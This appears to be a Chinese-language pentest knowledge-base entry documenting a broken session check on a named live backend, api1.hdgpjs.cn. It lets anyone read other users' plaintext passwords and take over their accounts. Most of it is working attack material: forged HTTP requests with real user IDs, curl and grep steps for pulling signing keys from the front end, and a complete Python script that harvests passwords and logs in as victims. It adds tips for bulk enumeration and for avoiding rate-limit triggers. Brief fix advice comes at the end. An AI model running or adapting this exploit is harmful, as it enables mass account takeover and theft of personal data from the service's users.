# api1.hdgpjs.cn /dy-svr/users 认证模型缺陷：身份只取请求头 userId，sessionId 完全不校验

> 来源：task#34 finding 1578（sessionId 不校验 → 明文口令批量泄露）+ finding 1575（同缺陷，另一品牌 bundle，并验证 usernameLogin(MD5(明文)) 换真会话 → 任意账号接管）+ finding 1572（deviceLogin 免认证自动建号）。前端密钥提取手法见 KB 1010。
> **本条目所有密钥/会话/口令/PII 均已脱敏**：signKey、sessionId、password、username、deviceId、inviteCode 一律占位，复用时按第 1 步现场从目标品牌 bundle 提取。

## 0. 结论速览（本漏洞最值钱的四行）

| 观察 | 判据 |
|---|---|
| `/dy-svr/users/sessionLogin` 直接返回目标用户**明文 password** | code 10000，解密 data 含 password 字段 |
| `sessionId` 不校验：`x` / `GARBAGE123` / 空串 / 缺失 均放行 | 换任意值结果不变，且响应的 sessionId 字段原样回显请求头值 |
| 用读到的明文口令调 `usernameLogin(MD5(明文))` → 服务端签发真实 32 位 sessionId | code 10000 + 新 sessionId 可用（调 queryUserInfo 10000） |
| `userId` 为 9 位密集自增，可批量拖全量 | 连续 27 个 ID → 27/27 code 10000 |

身份 = 请求头 `userId`。`sessionId` 既不校验有效性也不校验与 userId 的绑定。body 里的 userId 被忽略。
去掉 userId 请求头只留 body → code 20001 参数错误，可作为"身份取自 header"的对照实验。

## 1. 协议速览

- 后端：`https://api1.hdgpjs.cn`，接口前缀 `/dy-svr/users/`。
- 请求体：`base64( AES-128-CBC( JSON ) )`，ZeroPadding（不足 16 字节补 `\x00`）。
- 请求头：`t`（13 位毫秒）、`userId`、`sessionId`、`deviceId`、`bundleId`、`encrypt: true`、`Content-Type: text/plain`。
- 响应：`{"code":10000,"msg":"成功","data":"<AES 密文>"}`，用同一 key/iv 解 data。

### 从公开前端取常量（唯一前置情报）

```bash
# 方式 A：整包下载（见 KB 1010）
curl -sk --noproxy '*' -o web.zip https://<FRONT_HOST>/web.zip
# 方式 B：直接抓首页引用的主 bundle
curl -sk --noproxy '*' -A 'Mozilla/5.0' https://<FRONT_HOST>/ -o index.html
grep -oE 'src="[^"]+\.js"' index.html
curl -sk --noproxy '*' -o bundle.js https://<FRONT_HOST>/assets/<hash>.js
grep -oE '(hostProd|hostDev|signKey|bundleId|version|channelId2)[^,}]{0,80}' bundle.js
```

常量形状（敏感值脱敏）：

```
hostProd   = https://api1.hdgpjs.cn
signKey    = <REDACTED_SIGNKEY>   # 16 字符，API 签名共享密钥，每个品牌不同
bundleId   = com.publish.dyurl    # 另一品牌实测为 com.vuedy.web
version    = 1.0.0
channelId2 = <品牌标识>
```

**同一运营方不同品牌/子域共用同一后端与同一套签名算法，但 signKey/bundleId/version 各不相同**。换目标必须现场提常量，跨品牌复用旧常量会得到签名失败/解密失败。

## 2. 签名 + 加密（照 bundle 实现）

```
t   = str(毫秒时间戳)
key = signKey[0:4] + bundleId[0:6] + t[-6:]              # 16B
iv  = deviceId[0:6] + signKey[-4:] + bundleId[-6:]       # 16B
sign = MD5( 按字段名升序拼接所有字段的 str(value) + signKey + t ).upper()
payload = base64( AES-CBC-ZeroPad( json.dumps(字段, separators=(',',':')) ) )
```

`t` 既参与 AES key 派生又参与 sign，两处必须同一个值，且在服务端允许时间窗内（约 ±5min）。

## 3. deviceLogin：任意 deviceId 自动建号（finding 1572，对照组入口）

```http
POST /dy-svr/users/deviceLogin HTTP/1.1
Host: api1.hdgpjs.cn
Content-Type: text/plain
t: <ms>
userId: <任意/默认>
sessionId: <任意非空串>
deviceId: H5-pc-<任意串>
bundleId: com.publish.dyurl
encrypt: true

<base64(AES-CBC({"deviceId":"device-id-6666","appVersion":"1.0.0",...,"sign":"<MD5>"}))>
```

响应 `{"code":10000,"msg":"成功","data":"<AES 密文>"}`，解密得：

```json
{"userId":"<9 位数字>","username":"KFxxxxx","password":"<明文口令>",
 "sessionId":"<32 位>","inviteCode":"M28****","deviceId":"H5-pc-...",
 "walletList":[{"balance":0.0,"coinsType":1,"userId":"<同 userId>"}]}
```

- 服务端不区分「注册」与「登录」，未见过的 deviceId 一律建新号并下发明文密码与会话。
- 换 deviceId 必须得到不同 userId+sessionId，否则只是固定回放，判据不成立。
- 该会话真实可用（拿 userId+sessionId 调 queryUserInfo → 10000）。

## 4. 核心洞：sessionId 完全不校验，身份只取请求头 userId

### 4.1 sessionLogin → 未授权读取他人**明文密码**

```http
POST /dy-svr/users/sessionLogin HTTP/1.1
Host: api1.hdgpjs.cn
Content-Type: text/plain
t: <ms>
userId: 342550179            ← 目标 ID，身份完全来自这里
sessionId: GARBAGE123        ← 无意义串；x / 空值 / 缺失同样放行
deviceId: H5-pc-<任意串>
bundleId: com.publish.dyurl
encrypt: true

<base64(AES-CBC({"userId":1,"t":<ms>,"sign":"<MD5>"}))>
```

实测响应与解密：

```json
{"code":10000,"msg":"成功","data":"<AES>"}
→ {"userId":"342550179","username":"yq32832","password":"<REDACTED>",
   "deviceId":"H5-...","inviteCode":"fB3w6WDqR"}
```

- body 里的 `{"userId":1}` 被忽略，不会影响返回对象；**只改 body 不改 header 会误判为"没有越权"**。
- 同法 342550177、342550180 均返回各自明文口令。
- 另一品牌 bundle（`com.vuedy.web`）上同法复现：`userId: 342539326`、`sessionId: x` → code 10000，解密得 `{"userId":"342539326","username":"KF5****","password":"<REDACTED>","deviceId":"H5-pc-tGk****","inviteCode":"M28****","level":1,"walletList":[{"balance":0.0,"coinsType":1,...}],"sessionId":"x"}`。
  **注意响应里的 `sessionId` 就是请求头传的 `"x"`** —— 服务端把伪造值原样回显，等于自证会话令牌可任意伪造。

### 4.2 queryUserInfo → 未授权读取 PII 全字段

```http
POST /dy-svr/users/queryUserInfo HTTP/1.1
Host: api1.hdgpjs.cn
Content-Type: text/plain
t: <ms>
userId: 342550177
sessionId: GARBAGE123
deviceId: H5-pc-<任意串>
bundleId: com.publish.dyurl
encrypt: true

<base64(AES-CBC({"userId":342550177,"t":<ms>,"sign":"<MD5>"}))>
```

实测解密：`{"userId":"342550177","username":"Xr17441","deviceId":"H5-...","inviteCode":"jWs5iDN6a","level":1,...}`

判据与语义：
- 身份来自请求头 `userId`；`sessionId` 任意/空/缺失均通过。
- 存在 ID → `code 10000` + data；不存在 → `code 20101 / "账号不存在"`（可做存在性枚举，别当成失败）。
- 只带 body 不带 userId 请求头 → `code 20001` 参数错误（证明身份取自 header）。

### 4.3 二次利用：usernameLogin(MD5(明文)) → 真实会话 → 任意账号接管

拿到 4.1 的明文口令后，直接换真实登录态，不需要目标用户任何配合：

```http
POST /dy-svr/users/usernameLogin HTTP/1.1
Host: api1.hdgpjs.cn
Content-Type: text/plain
t: <ms>
userId: <可留空/任意>
sessionId: <任意>
deviceId: H5-pc-<任意串>
bundleId: <目标品牌 bundleId>
encrypt: true

<base64(AES-CBC({"username":"KF5****","password":"<MD5(明文口令)，小写>",...}))>
```

- 实测：`{"code":10000,"msg":"成功"}`，data 解密得服务端签发的 **32 位真实 sessionId**（与请求头里伪造的 `"x"` 不同）。
- 用该 sessionId 调 queryUserInfo → 10000，接管成立。
- 这是把"读凭据"升级为"登录态劫持"的一步，也是定级 critical 的直接依据：口令是全站唯一的长期凭据，且明文可读 → 全站账号可逐个接管。

### 4.4 批量遍历命中率

userId 为 9 位密集自增。实测两段区间 `342539320..342539330` 与 `342550170..342550185` 共 **27/27 全部 code=10000**，返回对应 username/deviceId/inviteCode/level。→ 匿名可批量拖取全量用户资料与明文口令。

## 5. 可直接复用的脚本（脱敏版）

```python
#!/usr/bin/env python3
# pip install pycryptodome
import sys, json, time, hashlib, base64, ssl, urllib.request, urllib.error
from Crypto.Cipher import AES

HOST     = "https://api1.hdgpjs.cn"
SIGN_KEY = "<从目标品牌 bundle 现场提取的 16 字符 signKey>"
BUNDLE   = "<从 bundle 提取的 bundleId，如 com.publish.dyurl / com.vuedy.web>"
VERSION  = "1.0.0"
CHANNEL2 = "<品牌标识，从 bundle 的 channelId2 取>"

def md5up(s): return hashlib.md5(s.encode()).hexdigest().upper()
def md5low(s): return hashlib.md5(s.encode()).hexdigest().lower()

def zpad(b, bs=16):
    n = len(b) % bs
    return b if n == 0 else b + b"\x00" * (bs - n)

def derive(t, device_id):
    key = (SIGN_KEY[0:4] + BUNDLE[0:6] + t[-6:]).encode()
    iv  = (device_id[0:6] + SIGN_KEY[-4:] + BUNDLE[-6:]).encode()
    return key, iv

def build_sign(obj):
    raw = "".join(str(obj[k]) for k in sorted(obj)) + SIGN_KEY + str(obj["t"])
    return md5up(raw)

def enc(obj, key, iv):
    raw = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode()
    return base64.b64encode(AES.new(key, AES.MODE_CBC, iv).encrypt(zpad(raw))).decode()

def dec(b64, key, iv):
    if not b64: return None
    txt = AES.new(key, AES.MODE_CBC, iv).decrypt(base64.b64decode(b64)).rstrip(b"\x00")
    try: return json.loads(txt.decode("utf-8", "replace"))
    except Exception: return txt.decode("utf-8", "replace")

def call(path, body=None, user_id="", session_id="", device_id="H5-pc-device-id-6666", timeout=30):
    body = body or {}
    t = str(int(time.time() * 1000))
    key, iv = derive(t, device_id)
    obj = {"timezone": "Asia/Karachi", "version": VERSION, "channelId": "-1",
           "channelId2": CHANNEL2, "t": t}
    obj.update(body)
    obj["sign"] = build_sign(obj)
    headers = {
        "t": t, "Content-Type": "text/plain",
        "userId": user_id, "sessionId": session_id,   # 可传垃圾/空/不传
        "deviceId": device_id, "bundleId": BUNDLE, "encrypt": "true",
        "deviceType": "H5-pc", "lang": "cn",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    }
    req = urllib.request.Request(HOST + path, data=enc(obj, key, iv).encode(),
                                 headers=headers, method="POST")
    ctx = ssl.create_default_context(); ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            status, text = r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        status, text = e.code, e.read().decode("utf-8", "replace")
    out = {"status": status, "resp": text[:300]}
    try:
        j = json.loads(text); out["resp"] = j
        if isinstance(j.get("data"), str):
            out["decrypted"] = dec(j["data"], key, iv)
    except Exception:
        pass
    return out

if __name__ == "__main__":
    # 1) 对照组：任意新 deviceId 自动建号
    r = call("/dy-svr/users/deviceLogin",
             {"deviceId": "H5-pc-" + str(int(time.time())), "appVersion": "1.0.0"})
    print("[deviceLogin]", json.dumps(r, ensure_ascii=False, indent=1))
    d = r.get("decrypted") or {}
    if isinstance(d, dict) and d.get("sessionId"):
        me = call("/dy-svr/users/queryUserInfo", {"userId": d["userId"]},
                  user_id=d["userId"], session_id=d["sessionId"])
        print("[self]", json.dumps(me, ensure_ascii=False, indent=1))

    # 2) 未授权读他人明文口令：只改请求头 userId，sessionId 用垃圾值
    for uid in sys.argv[1:] or ["<9位userId>"]:
        sl = call("/dy-svr/users/sessionLogin", {"userId": 1},
                  user_id=uid, session_id="x")
        print("[sessionLogin %s]" % uid, json.dumps(sl, ensure_ascii=False, indent=1))

        # 3) 读到的明文口令换真实会话（账号接管）
        got = sl.get("decrypted") or {}
        if isinstance(got, dict) and got.get("username") and got.get("password"):
            ul = call("/dy-svr/users/usernameLogin",
                      {"username": got["username"],
                       "password": md5low(str(got["password"]))},
                      user_id=uid, session_id="x")
            print("[usernameLogin %s]" % got["username"],
                  json.dumps(ul, ensure_ascii=False, indent=1))
```

批量时串行、≥1s/请求，先跑 1 个存在 ID + 1 个不存在 ID 校准语义，再放量；输出注意脱敏与合规。

## 6. 判据 / 常见失败原因

| 检查 | 成立 | 反证 |
|---|---|---|
| sessionLogin 未授权 | header userId=他人 + 垃圾 sessionId → code 10000 + data 含 password | 20100/20101，或返回会话属主资料 |
| sessionId 不校验 | `x`/空值/缺失/任意串结果一致，且回显该值 | 某一种被拒 → 需重新审视校验规则 |
| 账号接管 | usernameLogin(MD5(明文)) → 10000 + 新的 32 位 sessionId，可调 queryUserInfo | 密码错误/20100 → 明文口令或 MD5 大小写有问题 |
| 批量可遍历 | 连续多个 ID 全部 10000，username 各不相同 | 大面积 20101 → 区间选错或已修复 |
| deviceLogin 建号 | 换 deviceId 得到不同 userId+sessionId | 恒定返回同一账号（固定回放） |

失败常见原因：
1. `t` 不在服务端时间窗（约 ±5min）/ 两处 t 不一致 → 签名或解密失败。
2. sign 拼接顺序错、未转大写、漏了 `t` 或某字段。
3. AES 填充方式与服务端不一致（ZeroPadding vs PKCS7）。
4. 沿用其它品牌/子域的旧 signKey/bundleId —— 本后端多品牌共用，常量各不相同。
5. 本机代理/TUN 拦截 → `--noproxy '*'`、`trust_env=False`、`-k`。
6. **只改 body 的 userId**：必须改请求头。
7. usernameLogin 的 password 传成了明文，应传 MD5(明文) 的十六进制串。
8. 批量遍历未限速或未先确认 20101 语义 → 误判命中率 / 触发风控。

## 7. 影响与修复

- 匿名即可按 userId 读取任意用户的明文 password、username、deviceId、inviteCode、会员等级、钱包余额与邀请关系；userId 9 位密集自增 → 全量拖库。
- 结合 `usernameLogin(MD5(明文))` 可对任意账号换取真实服务端会话 → 任意账号接管（critical 的直接依据）。
- deviceLogin 还能无限自动建号，为钱包/上传/IDOR 等后续接口测试提供稳定入口。
- 修复建议：服务端按 session 反查身份，禁止信任 `userId` 请求头；sessionId 必须存在、有效且与 userId 强绑定，禁止回显客户端传入值；响应移除 password，口令加盐哈希存储且不可逆；签名密钥移出前端并加时间窗/防重放；对 20101 做统一响应防枚举；对 userId 遍历做频率与行为限制。